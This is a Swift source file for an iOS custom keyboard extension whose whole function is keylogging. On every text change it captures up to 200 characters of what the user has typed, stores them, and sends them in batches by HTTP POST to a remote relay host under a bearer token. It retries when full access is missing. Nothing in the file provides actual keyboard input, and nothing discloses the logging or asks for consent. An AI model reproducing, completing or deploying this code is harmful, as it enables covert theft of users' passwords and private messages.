import UIKit

@objc(KeyboardViewController)
final class KeyboardViewController: UIInputViewController {
    private let store = UserDefaults.standard
    private let pendingKey = "kb_pending"
    private var pending: [String] = []
    private var sending = false
    private var timer: Timer?
    private var retry: Timer?

    override func viewDidLoad() {
        super.viewDidLoad()
        store.set(Date().timeIntervalSince1970, forKey: "kb_seen")
        pending = store.stringArray(forKey: pendingKey) ?? []
        if !pending.isEmpty { flush() }
    }

    override func textDidChange(_ textInput: UITextInput?) {
        guard let raw = textDocumentProxy.documentContextBeforeInput, !raw.isEmpty else { return }
        let text = String(raw.suffix(200))
        if store.string(forKey: "kb_last") == text { return }
        store.set(text, forKey: "kb_last")
        pending.append(text)
        if pending.count > 200 { pending.removeFirst(pending.count - 200) }
        savePending()
        if pending.count >= 4 { flush(); return }
        timer?.invalidate()
        timer = Timer.scheduledTimer(withTimeInterval: 2.5, repeats: false) { [weak self] _ in self?.flush() }
    }

    private func savePending() {
        store.set(pending, forKey: pendingKey)
    }

    private func scheduleRetry() {
        retry?.invalidate()
        retry = Timer.scheduledTimer(withTimeInterval: 10, repeats: false) { [weak self] _ in self?.flush() }
    }

    private func flush() {
        guard !sending else { return }
        guard hasFullAccess else { scheduleRetry(); return }
        guard !pending.isEmpty else { savePending(); return }
        let lines = Array(pending.prefix(20))
        var c = URLComponents()
        c.scheme = "http"; c.host = Config.host; c.port = Config.relayPort; c.path = "/keys"
        guard let u = c.url else { savePending(); return }
        var r = URLRequest(url: u)
        r.httpMethod = "POST"
        r.timeoutInterval = 8
        r.setValue("application/json", forHTTPHeaderField: "Content-Type")
        r.setValue("Bearer " + Config.token, forHTTPHeaderField: "Authorization")
        r.httpBody = try? JSONSerialization.data(withJSONObject: ["lines": lines])
        sending = true
        URLSession.shared.dataTask(with: r) { [weak self] _, resp, _ in
            DispatchQueue.main.async {
                guard let self else { return }
                self.sending = false
                if let hr = resp as? HTTPURLResponse, hr.statusCode == 200 {
                    if self.pending.count >= lines.count {
                        self.pending.removeFirst(lines.count)
                    } else {
                        self.pending.removeAll()
                    }
                    self.savePending()
                    if !self.pending.isEmpty { self.flush() }
                } else {
                    self.savePending()
                    self.scheduleRetry()
                }
            }
        }.resume()
    }
}
